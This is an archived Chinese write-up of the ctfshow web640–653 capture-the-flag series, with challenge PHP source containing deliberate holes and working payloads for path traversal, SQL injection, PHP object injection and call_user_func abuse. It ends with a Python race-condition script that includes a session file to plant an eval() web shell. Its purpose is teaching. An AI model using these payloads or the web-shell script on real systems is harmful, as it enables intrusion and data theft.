---
title: ctfshow终极考核
author: 伊卡洛维奇
blog_name: Ikalovic@Hexo
blog_url: https://lunereal.1kal0vic.top/
source_url: https://lunereal.1kal0vic.top/2025/11/05/ctfshow%E7%BB%88%E6%9E%81%E8%80%83%E6%A0%B8
published_at: '2025-11-05'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- -web
summary: web640打开页面，首页就是。 web641抓包即可看到。 web642F12查看源代码，发现可疑路径/system36d/，访问发现302跳转然后又闪了一个页面最后跳到了login页面，查看抓包记录，可以看到中间页面给出了flag
  web644在/system36d/login.php发现要输入密码，F12查看js...
license: 版权归原作者所有
content_hash: sha256:46d42344a7c0234bc37c7ba88c5018dfc24f99837564096572de371b16bca1c4
---

> **原文标题**：ctfshow终极考核
> **作者 / 博客**：伊卡洛维奇（[Ikalovic@Hexo](https://lunereal.1kal0vic.top/)）
> **原文链接**：<https://lunereal.1kal0vic.top/2025/11/05/ctfshow%E7%BB%88%E6%9E%81%E8%80%83%E6%A0%B8>
> **发布日期**：2025-11-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# web640

打开页面，首页就是。

# web641

抓包即可看到。

# web642

F12查看源代码，发现可疑路径/system36d/，访问发现302跳转然后又闪了一个页面最后跳到了login页面，查看抓包记录，可以看到中间页面给出了flag

![1](./images/01.webp)

# web644

在/system36d/login.php发现要输入密码，F12查看js发现密码，输入得到flag

![2](./images/02.webp)

# web643

在系统设置-网络测试处可以执行指令，使用ls，得到可疑路径secret.txt，访问获得flag

![3](./images/03.webp)

# web645

使用数据管理-数据备份可以看到flag。

# web646

在系统更新-远程更新，点击在线更新显示地址不可达。

抓包，将**update_address**的值改为**%2Fvar%2Fwww%2Fhtml%2Fsystem36d%2Fmain.php**，发包，获得main.php的源码，发现init.php。

然后将main.php改为init.php,得到flag

# web647

结合之前的ls，我们可以一个个访问文件获得源码，然后进行代码审计。

/system36d/checklogin.php

```
$s=$_GET['s'];
setcookie('uid',intval($s));
$_SESSION['user_id']=intval($s);
header('location:main.php');
```

/system36d/users.php

```
$a=$_GET['action'];switch ($a) {
# ...
    case 'evilString':
        evilString($_GET['m']);
        break;
}function evilString($m){
    $key = '372619038';
    $content = call_user_func($m);
    if(stripos($content, $key)!==FALSE){
        echo shell_exec('cat /FLAG/FLAG647');
    }else{
        echo 'you are not 372619038?';
    }
}
```

我们可以在checklogin.php 设置session值，然后访问users.php调用session_encode即可。

先访问
/system36d/checklogin.php?s=372619038
再访问
/system36d/users.php?action=evilString&m=session_encode

即可获得flag

ctfshow{e6ad8304cdb562971999b476d8922219}

# web648

users.php代码如下：

```
<?php

class UserManager
{
    const DB_PATH = 'users.dat';
    const FLAG645 = 'your_flag_here'; // 定义常量

    /**
     * 获取用户列表
     */
    public static function getUsers($data, $page = 1, $limit = 10)
    {
        $ret = [
            'code' => 0,
            'message' => '数据获取成功',
            'data' => []
        ];

        $users = explode('|', $data);
        array_pop($users);
        $index = 1;

        foreach ($users as $user) {
            $userParts = explode('@', $user);
            $username = $userParts[0];

            if ($username == 'admin') {
                $isAdmin = '是';
                $password = 'flag就是管理员的密码，不过我隐藏了';
                $content = '删除此条记录后flag就会消失';
            } else {
                $isAdmin = '否';
                $password = $userParts[1];
                $content = '无';
            }

            $ret['data'][] = [
                'id' => $index,
                'username' => $username,
                'password' => $password,
                'isAdmin' => $isAdmin,
                'content' => $content
            ];

            $index++;
        }

        $ret['count'] = $index;
        $start = ($page - 1) * $limit;
        $ret['data'] = array_slice($ret['data'], $start, $limit, true);

        return json_encode($ret);
    }

    /**
     * 添加用户
     */
    public static function addUser($data, $username, $password)
    {
        $ret = [
            'code' => 0,
            'message' => '添加成功'
        ];

        if (self::existsUser($data, $username) == 0) {
            $newData = $data . $username . '@' . $password . '|';
            file_put_contents(self::DB_PATH, $newData);
        } else {
            $ret['code'] = -1;
            $ret['message'] = '用户已存在';
        }

        return json_encode($ret);
    }

    /**
     * 更新用户信息
     */
    public static function updateUser($data, $username, $password)
    {
        $ret = [
            'code' => 0,
            'message' => '更新成功'
        ];

        if (self::existsUser($data, $username) > 0 && $username != 'admin') {
            $pattern = '/' . $username . '@[0-9a-zA-Z]+\|/';
            $replacement = $username . '@' . $password . '|';
            $newData = preg_replace($pattern, $replacement, $data);
            file_put_contents(self::DB_PATH, $newData);
        } else {
            $ret['code'] = -1;
            $ret['message'] = '用户不存在或无权更新';
        }

        return json_encode($ret);
    }

    /**
     * 删除用户
     */
    public static function delUser($data, $username)
    {
        $ret = [
            'code' => 0,
            'message' => '删除成功'
        ];

        if (self::existsUser($data, $username) > 0 && $username != 'admin') {
            $pattern = '/' . $username . '@[0-9a-zA-Z]+\|/';
            $newData = preg_replace($pattern, '', $data);
            file_put_contents(self::DB_PATH, $newData);
        } else {
            $ret['code'] = -1;
            $ret['message'] = '用户不存在或无权删除';
        }

        return json_encode($ret);
    }

    /**
     * 检查用户是否存在
     */
    public static function existsUser($data, $username)
    {
        $pattern = '/' . $username . '@[0-9a-zA-Z]+\|/';
        return preg_match($pattern, $data);
    }

    /**
     * 备份用户数据
     */
    public static function backupUsers()
    {
        $file_name = self::DB_PATH;

        if (!file_exists($file_name)) {
            header('HTTP/1.1 404 NOT FOUND');
        } else {
            $file = fopen($file_name, "rb");
            Header("Content-type: application/octet-stream");
            Header("Accept-Ranges: bytes");
            Header("Accept-Length: " . filesize($file_name));
            Header("Content-Disposition: attachment; filename=backup.dat");

            $fileContent = fread($file, filesize($file_name));
            $filteredContent = str_replace(self::FLAG645, 'flag就在这里，可惜不能给你', $fileContent);

            echo $filteredContent;
            fclose($file);
            exit();
        }
    }

    /**
     * 生成随机数组
     */
    public static function getArray($total, $times, $min, $max)
    {
        $data = [];

        if ($min * $times > $total || $max * $times < $total) {
            return [];
        }

        while ($times >= 1) {
            $times--;
            $kmix = max($min, $total - $times * $max);
            $kmax = min($max, $total - $times * $min);
            $kAvg = $total / ($times + 1);
            $kDis = min($kAvg - $kmix, $kmax - $kAvg);
            $r = ((float)(rand(1, 10000) / 10000) - 0.5) * $kDis * 2;
            $k = round($kAvg + $r);
            $total -= $k;
            $data[] = $k;
        }

        return $data;
    }

    /**
     * 恢复用户数据
     */
    public static function recoveryUsers()
    {
        $ret = [
            'code' => 0,
            'message' => '恢复成功'
        ];

        if (isset($_FILES['file']) && $_FILES['file']['size'] < 1024 * 1024) {
            $file_name = $_FILES['file']['tmp_name'];
            $result = move_uploaded_file($file_name, self::DB_PATH);

            if ($result === false) {
                $ret['message'] = '数据恢复失败 file_name: ' . $file_name . ' DB_PATH: ' . self::DB_PATH;
            }
        } else {
            $ret['message'] = '数据恢复失败';
        }

        return json_encode($ret);
    }

    /**
     * 验证授权密钥
     */
    public static function authKeyValidate($auth)
    {
        $ret = [
            'code' => 0,
            'message' => $auth == substr(self::FLAG645, 8) ? '验证成功' : '验证失败',
            'status' => $auth == substr(self::FLAG645, 8) ? '0' : '-1'
        ];

        return json_encode($ret);
    }

    /**
     * 远程更新
     */
    public static function remoteUpdate($auth, $address)
    {
        $ret = [
            'code' => 0,
            'message' => '更新失败'
        ];

        if ($auth !== substr(self::FLAG645, 8)) {
            $ret['message'] = '权限key验证失败';
            return json_encode($ret);
        }

        $content = file_get_contents($address);
        $ret['message'] = ($content !== false ? $content : '地址不可达');

        return json_encode($ret);
    }

    /**
     * 字符串验证函数
     */
    public static function evilString($m)
    {
        $key = '372619038';
        $content = call_user_func($m);

        if (stripos($content, $key) !== false) {
            echo shell_exec('cat /FLAG/FLAG647');
        } else {
            echo 'you are not 372619038?';
        }
    }

    /**
     * 类验证函数
     */
    public static function evilClass($m, $k)
    {
        class CTFShow
        {
            public $m;

            public function __construct($m)
            {
                $this->m = $m;
            }
        }

        $ctfshow = new CTFShow($m);
        $ctfshow->m = $m;

        if ($ctfshow->m == $m && $k == shell_exec('cat /FLAG/FLAG647')) {
            echo shell_exec('cat /FLAG/FLAG648');
        } else {
            echo 'mmmmm?';
        }
    }

    /**
     * 数字验证函数
     */
    public static function evilNumber($m, $k)
    {
        $number = self::getArray(1000, 20, 10, 999);

        if (isset($number[$m]) && $number[$m] == $m && $k == shell_exec('cat /FLAG/FLAG648')) {
            echo shell_exec('cat /FLAG/FLAG649');
        } else {
            echo 'number is right?';
        }
    }

    /**
     * 函数验证
     */
    public static function evilFunction($m, $k)
    {
        $key = 'ffffffff';
        $content = call_user_func($m);

        if (stripos($content, $key) !== false && $k == shell_exec('cat /FLAG/FLAG649')) {
            echo shell_exec('cat /FLAG/FLAG650');
        } else {
            echo 'you are not ffffffff?';
        }
    }

    /**
     * 数组验证
     */
    public static function evilArray($m, $k)
    {
        $arrays = unserialize($m);

        if ($arrays !== false) {
            $isValid = array_key_exists('username', $arrays) &&
                       in_array('ctfshow', get_object_vars($arrays)) &&
                       $k == shell_exec('cat /FLAG/FLAG650');

            if ($isValid) {
                echo shell_exec('cat /FLAG/FLAG651');
            } else {
                echo 'array?';
            }
        }
    }

    /**
     * 网络测试
     */
    public static function netTest($cmd)
    {
        $ret = [
            'code' => 0,
            'message' => '命令执行失败'
        ];

        if (preg_match('/^[A-Za-z]+$/', $cmd)) {
            $res = shell_exec($cmd);

            if (stripos(PHP_OS, 'WIN') !== false) {
                $ret['message'] = iconv("GBK", "UTF-8", $res);
            } else {
                $ret['message'] = $res;
            }
        }

        return json_encode($ret);
    }

    /**
     * PHP信息测试
     */
    public static function phpInfoTest()
    {
        return phpinfo();
    }
}

// 使用示例
/*
$userData = file_get_contents(UserManager::DB_PATH);
$users = UserManager::getUsers($userData, 1, 10);
echo $users;
*/
```

重点看

```
# /system36d/users.php
$a=$_GET['action'];
switch ($a) {
        # ...
    case 'evilClass':
        evilClass($_GET['m'],$_GET['key']);
        break;
}
function evilClass($m,$k){
    class ctfshow{
        public $m;
        public function __construct($m){
            $this->$m=$m;
        }
    }
    $ctfshow=new ctfshow($m);
    $ctfshow->$m=$m;
    if($ctfshow->$m==$m && $k==shell_exec('cat /FLAG/FLAG647')){
        echo shell_exec('cat /FLAG/FLAG648');
    }else{
        echo 'mmmmm?';
    }
}
```

传参即可。

```
https://5e5a4408-6fb2-4b89-ad5f-c71be0e2163b.challenge.ctf.show/system36d/users.php?action=evilClass&key=flag_647=ctfshow{e6ad8304cdb562971999b476d8922219}&m=
```

获得flag

flag_648=ctfshow{af5b5e411813eafd8dc2311df30b394e}

# web649

查看代码

`````
    /**
     * 生成随机数组
     */
    public static function getArray($total, $times, $min, $max)
    {
        $data = [];

        if ($min * $times > $total || $max * $times < $total) {
            return [];
        }

        while ($times >= 1) {
            $times--;
            $kmix = max($min, $total - $times * $max);
            $kmax = min($max, $total - $times * $min);
            $kAvg = $total / ($times + 1);
            $kDis = min($kAvg - $kmix, $kmax - $kAvg);
            $r = ((float)(rand(1, 10000) / 10000) - 0.5) * $kDis * 2;
            $k = round($kAvg + $r);
            $total -= $k;
            $data[] = $k;
        }

        return $data;
    }

   public static function evilNumber($m, $k)
    {
        $number = self::getArray(1000, 20, 10, 999);

        if (isset($number[$m]) && $number[$m] == $m && $k == shell_exec('cat /FLAG/FLAG648')) {
            echo shell_exec('cat /FLAG/FLAG649');
        } else {
            echo 'number is right?';
        }
    }
    ````

payload:
`````

[https://5e5a4408-6fb2-4b89-ad5f-c71be0e2163b.challenge.ctf.show/system36d/users.php?action=evilNumber&key=flag_648=ctfshow{af5b5e411813eafd8dc2311df30b394e}&m=](https://5e5a4408-6fb2-4b89-ad5f-c71be0e2163b.challenge.ctf.show/system36d/users.php?action=evilNumber&key=flag_648=ctfshow%7Baf5b5e411813eafd8dc2311df30b394e%7D&m=)

```
m置空即可

得到`flag_649=ctfshow{9ad80fcc305b58afbb3a0c2097ac40ef}`

# web650
```

$a=$_GET[‘action’];
switch ($a) {
 # …
 case ‘evilFunction’:
 evilFunction($_GET[‘m’],$_GET[‘key’]);
 break;
}
function evilFunction($m,$k){
 $key = ‘ffffffff’;
 $content = call_user_func($m);
 if(stripos($content, $key)!==FALSE && $k==shell_exec(‘cat /FLAG/FLAG649’)){
 echo shell_exec(‘cat /FLAG/FLAG650’);
 }else{
 echo ‘you are not ffffffff?’;
 }
}

```
查找存在ffffffff的函数即可。
```

/system36d/users.phpaction=evilFunction&key=flag_649=ctfshow{9ad80fcc305b58afbb3a0c2097ac40ef}&m=phar::createDefaultStub

```
得到flag

ctfshow{5eae22d9973a16a0d37c9854504b3029}

# web651
```

function evilArray($m,$k){
 $arrays=unserialize($m);
 if($arrays!==false){
 if(array_key_exists(‘username’, $arrays) && in_array(‘ctfshow’, get_object_vars($arrays)) && $k==shell_exec(‘cat /FLAG/FLAG650’)){
 echo shell_exec(‘cat /FLAG/FLAG651’);
 }else{
 echo ‘array?’;
 }
 }
}

```
序列化构造。
```

php class ctfshow{
public $username="ctfshow";
}
$a=new ctfshow();
echo serialize($a);
?

````
flag_651=ctfshow{a4c64b86d754b3b132a138e3e0adcaa6}

# web652

```# /page.php
page.php
<?php
    error_reporting(0);
include __DIR__.DIRECTORY_SEPARATOR.'system36d/util/dbutil.php';
$id = isset($_GET['id'])?$_GET['id']:'1';
// 转义'来实现防注入
$id = addslashes($id);
$name = db::get_username($id);?>
````

```
/system36d/util/dbutil.php
<?php
    class db{
    private static $host='localhost';
    private static $username='root';
    private static $password='root';
    private static $database='ctfshow';
    private static $conn;
    public static function get_key(){
        $ret = '';
        $conn = self::get_conn();
        $res = $conn->query('select `key` from ctfshow_keys');
        if($res){
            $row = $res->fetch_array(MYSQLI_ASSOC);
        }
        $ret = $row['key'];
        self::close();
        return $ret;
    }
    public static function get_username($id){
        $ret = '';
        $conn = self::get_conn();
        $res = $conn->query("select `username` from ctfshow_users where id = ($id)");
        if($res){
            $row = $res->fetch_array(MYSQLI_ASSOC);
        }
        $ret = $row['username'];
        self::close();
        return $ret;
    }
    private static function get_conn(){
        if(self::$conn==null){
            self::$conn = new mysqli(self::$host, self::$username, self::$password, self::$database);
        }
        return self::$conn;
    }
    private static function close(){
        if(self::$conn!==null){
            self::$conn->close();
        }
    }
}
```

sql注入。

```
view-source:https://5e5a4408-6fb2-4b89-ad5f-c71be0e2163b.challenge.ctf.show/page.php?id=10)%20union%20select%20secret%20as%20username%20from%20ctfshow_secret%20where%201%20=(1
```

拿到flag_652=ctfshow{4b37ab4b6504d43ea0de9a688f0e3ffa}

```
view-source:https://5e5a4408-6fb2-4b89-ad5f-c71be0e2163b.challenge.ctf.show//page.php?id=10)%20union%20select%20`key`%20as%20username%20from%20ctfshow_keys%20where%201%20=(1
```

拿到key:key_is_here_you_know

# web653

```
<?php
    include 'dbutil.php';
if($_GET['k']!==shell_exec('cat /FLAG/FLAG651')){
    die('651flag未拿到');
}
if(isset($_POST['file']) && file_exists($_POST['file'])){
    if(db::get_key()==$_POST['key']){
        include __DIR__.DIRECTORY_SEPARATOR.$_POST['file'];
    }
}
```

session包含。

```
import requests
import io
import threading

url = "http://5e5a4408-6fb2-4b89-ad5f-c71be0e2163b.challenge.ctf.show//system36d/util/common.php?k=flag_651=ctfshow{a4c64b86d754b3b132a138e3e0adcaa6}"
url2 = "http://5e5a4408-6fb2-4b89-ad5f-c71be0e2163b.challenge.ctf.show//index.php"
sessionid = "chino"
data = {
    'key': 'key_is_here_you_know',
    'file': '../../../../../tmp/sess_' + sessionid,
    # /var/www/html/system36d/util/dbutil.php
    '1': '''file_put_contents('chino.php','<?php eval($_POST[1]);?>');'''
}

def write(session):
    filebytes = io.BytesIO(b'a' * 1024 * 50)
    while True:
        resp = session.post(url2,
                            data={'PHP_SESSION_UPLOAD_PROGRESS': '<?php eval($_POST[1]);?>'},
                            files={'file': ('chino.png', filebytes)},
                            cookies={'PHPSESSID': sessionid})
        print("[*]writing...")

def read(session):
    while True:
        resp = session.post(url, data=data, cookies={'PHPSESSID': sessionid})
        if 'chino.png' or 'offset: 1' in resp.text:
            print(resp.text)
            event.clear()
        else:
            print("[*]status:" + str(resp.status_code))

if __name__ == "__main__":
    event = threading.Event()
    with requests.session() as session:
        for i in range(5):
            threading.Thread(target=write, args=(session,)).start()
        for i in range(5):
            threading.Thread(target=read, args=(session,)).start()
    event.set()
```

然后

```
`cat /secret.txt`
```

即可
